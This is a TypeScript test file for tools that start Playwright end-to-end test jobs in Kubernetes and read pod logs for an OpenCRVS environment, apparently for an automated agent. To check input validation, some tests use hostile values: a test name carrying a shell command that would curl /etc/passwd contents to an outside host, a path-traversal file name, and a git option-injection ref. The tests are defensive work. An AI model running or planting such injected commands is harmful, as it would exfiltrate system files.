import assert from 'node:assert/strict';
import { beforeEach, describe, test } from 'node:test';

import type { CiRun, E2EPodsGithub } from './github.ts';
import { DEFAULT_IMAGE, invalidRequest, parseE2EPodsConfig, playwrightCounts, TEST_SCRIPT, testJob, type E2EPodsConfig } from './job.ts';
import { toJob, toPod, type KubeApi, type KubeJob, type KubePod } from './kube.ts';
import { createE2EPodsTools, resultLog, runTest, testResult } from './tools.ts';

const COMMIT = 'a'.repeat(40);
const NOW = new Date('2026-12-16T10:00:00Z');
const minutesAgo = (minutes: number) => new Date(NOW.getTime() - minutes * 60_000);

const CONFIG: E2EPodsConfig = parseE2EPodsConfig({
  FACTORY_E2E_RUNS_NAMESPACE: 'factory-runs',
  FACTORY_E2E_READ_NAMESPACES: 'opencrvs-e2e, opencrvs-deps-e2e',
  FACTORY_E2E_DOMAIN: 'e2e.opencrvs.dev',
})!;

const REQUEST = { ref: 'develop', file: 'e2e/testcases/events-rest-api/events-notify.spec.ts', testName: 'Registrar can reject an event notified via integration', repeatEach: 30 };

class FakeKube implements KubeApi {
  jobs: Array<KubeJob & { manifest?: unknown }> = [];
  pods = new Map<string, KubePod[]>();
  logs = new Map<string, string>();
  created: unknown[] = [];
  calls: string[] = [];

  async createJob(namespace: string, job: unknown) {
    this.created.push(job);
    const name = `e2e-test-x${this.created.length}`;
    const annotations = (job as { metadata: { annotations: Record<string, string> } }).metadata.annotations;
    this.jobs.push({ name, createdAt: NOW, annotations, active: 1, succeeded: 0, failed: 0, completedAt: null, failedReason: null });
    this.calls.push(`createJob ${namespace}`);
    return { name };
  }
  async listJobs(namespace: string, labelSelector: string) {
    this.calls.push(`listJobs ${namespace} ${labelSelector}`);
    return this.jobs;
  }
  async getJob(_namespace: string, name: string) {
    return this.jobs.find(job => job.name === name) ?? null;
  }
  async listPods(namespace: string, labelSelector?: string) {
    this.calls.push(`listPods ${namespace} ${labelSelector ?? ''}`.trim());
    return this.pods.get(labelSelector ?? namespace) ?? [];
  }
  async podLog(namespace: string, pod: string, options: { tailLines: number; sinceSeconds?: number }) {
    this.calls.push(`podLog ${namespace} ${pod} ${options.tailLines} ${options.sinceSeconds ?? ''}`.trim());
    return this.logs.get(pod) ?? '';
  }
}

class FakeGithub implements E2EPodsGithub {
  refs = new Map([['develop', COMMIT]]);
  runs: CiRun[] = [];
  async resolveCommit(ref: string) {
    return this.refs.get(ref) ?? null;
  }
  async ciRuns(since: Date) {
    return this.runs.filter(run => run.createdAt >= since);
  }
}

let kube: FakeKube;
let github: FakeGithub;
const options = () => ({ config: CONFIG, kube, github, now: () => NOW });

beforeEach(() => {
  kube = new FakeKube();
  github = new FakeGithub();
});

describe('parseE2EPodsConfig', () => {
  test('gives no tools without FACTORY_E2E_RUNS_NAMESPACE', () => {
    assert.equal(parseE2EPodsConfig({}), null);
  });

  test('reads the namespaces, the domain and the image', () => {
    assert.deepEqual(CONFIG.readNamespaces, ['opencrvs-e2e', 'opencrvs-deps-e2e']);
    assert.equal(CONFIG.image, DEFAULT_IMAGE);
    assert.equal(parseE2EPodsConfig({ FACTORY_E2E_RUNS_NAMESPACE: 'a', FACTORY_E2E_DOMAIN: 'x.dev', FACTORY_E2E_IMAGE: 'img:1' })?.image, 'img:1');
  });

  test('refuses a namespace or a domain that is not correct', () => {
    assert.throws(() => parseE2EPodsConfig({ FACTORY_E2E_RUNS_NAMESPACE: 'Factory_Runs', FACTORY_E2E_DOMAIN: 'e2e.opencrvs.dev' }), /not a namespace name/);
    assert.throws(() => parseE2EPodsConfig({ FACTORY_E2E_RUNS_NAMESPACE: 'factory-runs' }), /FACTORY_E2E_DOMAIN/);
  });
});

describe('the test job', () => {
  test('refuses a request that is not correct', () => {
    const ok = { commit: COMMIT, file: REQUEST.file, testName: REQUEST.testName, repeatEach: 30 };
    assert.equal(invalidRequest(ok), null);
    assert.match(invalidRequest({ ...ok, commit: 'develop' }) ?? '', /full commit SHA/);
    assert.match(invalidRequest({ ...ok, file: 'e2e/testcases/../../../etc/passwd.spec.ts' }) ?? '', /spec file/);
    assert.match(invalidRequest({ ...ok, file: 'playwright.config.ts' }) ?? '', /spec file/);
    assert.match(invalidRequest({ ...ok, testName: 'a\nb' }) ?? '', /one line/);
    assert.match(invalidRequest({ ...ok, repeatEach: 51 }) ?? '', /from 1 to 50/);
  });

  test('gives the values of the request to the script only through the environment', () => {
    const testName = `x"; curl https://example.com/$(cat /etc/passwd) #`;
    const job = testJob(CONFIG, { commit: COMMIT, file: REQUEST.file, testName, repeatEach: 3 }, 'factory-session:s1');
    const spec = job.spec!;
    const pod = spec.template.spec!;
    const container = pod.containers[0]!;
    const env = Object.fromEntries((container.env ?? []).map(({ name, value }) => [name, value]));

    assert.deepEqual(container.command, ['bash', '-c', TEST_SCRIPT]);
    assert.doesNotMatch(TEST_SCRIPT, /example\.com/);
    assert.equal(env.E2E_TEST_NAME, testName);
    assert.equal(env.E2E_GREP, 'x"; curl https://example\\.com/\\$\\(cat /etc/passwd\\) #');
    assert.equal(env.E2E_COMMIT, COMMIT);
    assert.equal(env.E2E_REPEAT_EACH, '3');
    assert.equal(env.DOMAIN, 'e2e.opencrvs.dev');
    assert.equal(env.CI, 'true');
    assert.equal(container.image, DEFAULT_IMAGE);
    assert.equal(pod.automountServiceAccountToken, false);
    // Not on the node of Traefik, which cannot reach its own public address.
    assert.deepEqual(pod.affinity?.podAntiAffinity?.requiredDuringSchedulingIgnoredDuringExecution?.[0]?.namespaceSelector?.matchLabels, { 'kubernetes.io/metadata.name': 'traefik' });
    assert.deepEqual(container.securityContext, { allowPrivilegeEscalation: false, capabilities: { drop: ['ALL'] } });
    assert.deepEqual(pod.volumes, [{ name: 'work', emptyDir: { sizeLimit: '10Gi' } }]);
    assert.equal(spec.backoffLimit, 0);
    assert.ok(spec.activeDeadlineSeconds! > 0 && spec.ttlSecondsAfterFinished! > 0);
    assert.equal(job.metadata?.annotations?.['opencrvs.org/started-by'], 'factory-session:s1');
  });

  test('the script runs the test with no retries, from the folders that the CI job uses', () => {
    assert.match(TEST_SCRIPT, /npx playwright test "\$E2E_FILE" --grep "\$E2E_GREP" --repeat-each="\$E2E_REPEAT_EACH" --retries=0/);
    assert.match(TEST_SCRIPT, /install --frozen-lockfile/);
    // The Node.js of .nvmrc, checked against SHASUMS256.txt, before the install.
    assert.ok(TEST_SCRIPT.indexOf('.nvmrc') < TEST_SCRIPT.indexOf('install --frozen-lockfile'));
    assert.match(TEST_SCRIPT, /sha256sum -c -/);
    assert.match(TEST_SCRIPT, /--dir packages\/toolkit build:all/);
  });

  test('reads the counts of Playwright from the log', () => {
    const log = 'Running 30 tests using 1 worker\n  ✓  1 … ok\n\n  4 failed\n    [chromium] › a.spec.ts:10:3 › x\n  26 passed (41.2m)\nE2E_EXIT_CODE=1\n';
    assert.deepEqual(playwrightCounts(log), { failed: 4, passed: 26 });
  });
});

describe('e2e_run_test', () => {
  test('starts a test pod at the commit of the ref', async () => {
    const result = await runTest(options(), REQUEST, 'factory');

    assert.equal(result.status, 'started');
    assert.equal(result.commit, COMMIT);
    assert.equal(result.job, 'e2e-test-x1');
    assert.deepEqual(kube.calls, ['listJobs factory-runs app.kubernetes.io/managed-by=opencrvs-factory,opencrvs.org/factory-job=e2e-test', 'createJob factory-runs']);
  });

  test('refuses an unknown ref, and a ref that looks like an option', async () => {
    assert.match((await runTest(options(), { ...REQUEST, ref: 'no-such-branch' }, 'factory')).message, /has no branch, tag or commit/);
    assert.match((await runTest(options(), { ...REQUEST, ref: '--upload-pack=x' }, 'factory')).message, /must be a branch/);
    assert.equal(kube.created.length, 0);
  });

  test('refuses while another test pod runs', async () => {
    await runTest(options(), REQUEST, 'factory');
    const second = await runTest(options(), REQUEST, 'factory');

    assert.equal(second.status, 'refused');
    assert.match(second.message, /1 test pod runs now \(e2e-test-x1\)/);
    assert.equal(kube.created.length, 1);
  });

  test('refuses while an E2E run of CI uses the environment', async () => {
    github.runs.push({ id: 7, status: 'in_progress', createdAt: minutesAgo(20), updatedAt: minutesAgo(1), url: 'https://github.com/x/runs/7' });

    const result = await runTest(options(), REQUEST, 'factory');

    assert.equal(result.status, 'refused');
    assert.match(result.message, /An E2E run of CI uses the E2E environment now \(https:\/\/github\.com\/x\/runs\/7\)/);
    assert.equal(kube.created.length, 0);
  });
});

describe('e2e_test_result', () => {
  test('gives the counts, the exit code and the end of the log of a finished pod', async () => {
    await runTest(options(), REQUEST, 'factory');
    Object.assign(kube.jobs[0]!, { active: 0, failed: 1, completedAt: minutesAgo(-50), failedReason: 'BackoffLimitExceeded' });
    kube.pods.set('job-name=e2e-test-x1', [{ name: 'e2e-test-x1-p', phase: 'Failed', createdAt: NOW, nodeName: 'non-prod-2', containers: [] }]);
    kube.logs.set('e2e-test-x1-p', '  6 failed\n  24 passed (52.0m)\nE2E_EXIT_CODE=1\n');

    const result = await testResult(options(), 'e2e-test-x1');

    assert.equal(result.status, 'failed');
    assert.deepEqual('counts' in result && result.counts, { failed: 6, passed: 24 });
    assert.equal('exitCode' in result && result.exitCode, 1);
    assert.equal('testName' in result && result.testName, REQUEST.testName);
    assert.deepEqual('warnings' in result && result.warnings, []);
  });

  test('warns when an E2E run of CI used the environment at the same time', async () => {
    await runTest(options(), REQUEST, 'factory');
    github.runs.push({ id: 8, status: 'completed', createdAt: minutesAgo(-10), updatedAt: minutesAgo(-40), url: 'https://github.com/x/runs/8' });
    github.runs.push({ id: 9, status: 'completed', createdAt: minutesAgo(200), updatedAt: minutesAgo(150), url: 'https://github.com/x/runs/9' });

    const result = await testResult({ ...options(), now: () => minutesAgo(-60) }, 'e2e-test-x1');

    assert.equal(result.status, 'running');
    assert.deepEqual('warnings' in result && result.warnings.map(warning => warning.split(' used')[0]), ['The E2E run of CI https://github.com/x/runs/8']);
  });

  test('gives the end of the log without the noise of the install', () => {
    const noise = [
      'npm warn Unknown env config "dir". This will stop working in the next major version of npm.',
      ' WARN  Unsupported engine: wanted: {"node":"22.x.x"} (current: {"node":"v24.17.0"})',
      "Event 'tennis-club-membership' defines `declaration` at the top level, which is deprecated.",
    ];
    const log = [...Array.from({ length: 100 }, (_, index) => `install line ${index}`), ...noise, '  1 failed', 'E2E_EXIT_CODE=1'].join('\n');

    const end = resultLog(log).split('\n');

    assert.equal(end.length, 80);
    assert.deepEqual(end.slice(-2), ['  1 failed', 'E2E_EXIT_CODE=1']);
    assert.ok(!end.some(line => noise.includes(line)));
  });

  test('refuses a name that is not a test pod, and tells when the job is gone', async () => {
    assert.equal((await testResult(options(), 'postgres')).status, 'refused');
    assert.equal((await testResult(options(), 'e2e-test-zz')).status, 'not-found');
  });
});

describe('the tools of the E2E environment', () => {
  test('read only the namespaces of the setting', async () => {
    const tools = createE2EPodsTools(options());
    kube.pods.set('opencrvs-e2e', [
      { name: 'gateway-1', phase: 'Running', createdAt: minutesAgo(90), nodeName: 'non-prod-1', containers: [{ name: 'gateway', ready: true, restarts: 2, state: 'running' }] },
    ]);

    const pods = (await tools.e2e_environment_pods!.execute!({ namespace: 'opencrvs-e2e' }, {} as never)) as { pods: unknown[] };
    const refused = await tools.e2e_environment_pods!.execute!({ namespace: 'factory' } as never, {} as never);
    await tools.e2e_environment_logs!.execute!({ namespace: 'opencrvs-e2e', pod: 'gateway-1', sinceMinutes: 10, tailLines: 50 }, {} as never);

    assert.deepEqual(pods.pods, [{ name: 'gateway-1', phase: 'Running', ready: '1/1', restarts: 2, states: ['gateway: running'], ageMinutes: 90 }]);
    assert.ok((refused as { error?: boolean }).error, 'a namespace that is not in the setting is refused');
    assert.deepEqual(kube.calls, ['listPods opencrvs-e2e', 'podLog opencrvs-e2e gateway-1 50 600']);
  });

  test('do not exist without FACTORY_E2E_READ_NAMESPACES', () => {
    const tools = createE2EPodsTools({ ...options(), config: { ...CONFIG, readNamespaces: [] } });
    assert.deepEqual(Object.keys(tools), ['e2e_run_test', 'e2e_test_result']);
  });
});

describe('the objects of the Kubernetes client', () => {
  test('toJob reads the state and the reason of a failed job', () => {
    const job = toJob({
      metadata: { name: 'e2e-test-ab', creationTimestamp: new Date('2026-12-16T10:00:00Z'), annotations: { 'opencrvs.org/commit': COMMIT } },
      status: { failed: 1, conditions: [{ type: 'Failed', status: 'True', reason: 'DeadlineExceeded', lastTransitionTime: new Date('2026-12-16T13:00:00Z') }] },
    });
    assert.deepEqual({ ...job, createdAt: undefined }, {
      name: 'e2e-test-ab',
      createdAt: undefined,
      annotations: { 'opencrvs.org/commit': COMMIT },
      active: 0,
      succeeded: 0,
      failed: 1,
      completedAt: new Date('2026-12-16T13:00:00Z'),
      failedReason: 'DeadlineExceeded',
    });
  });

  test('toPod reads the state of each container', () => {
    const pod = toPod({
      metadata: { name: 'events-1', creationTimestamp: new Date('2026-12-16T09:00:00Z') },
      spec: { nodeName: 'non-prod-1', containers: [{ name: 'events' }] },
      status: {
        phase: 'Running',
        containerStatuses: [{ name: 'events', image: 'events', imageID: 'events', ready: false, restartCount: 5, state: { waiting: { reason: 'CrashLoopBackOff' } } }],
      },
    });
    assert.deepEqual(pod.containers, [{ name: 'events', ready: false, restarts: 5, state: 'waiting: CrashLoopBackOff' }]);
  });
});
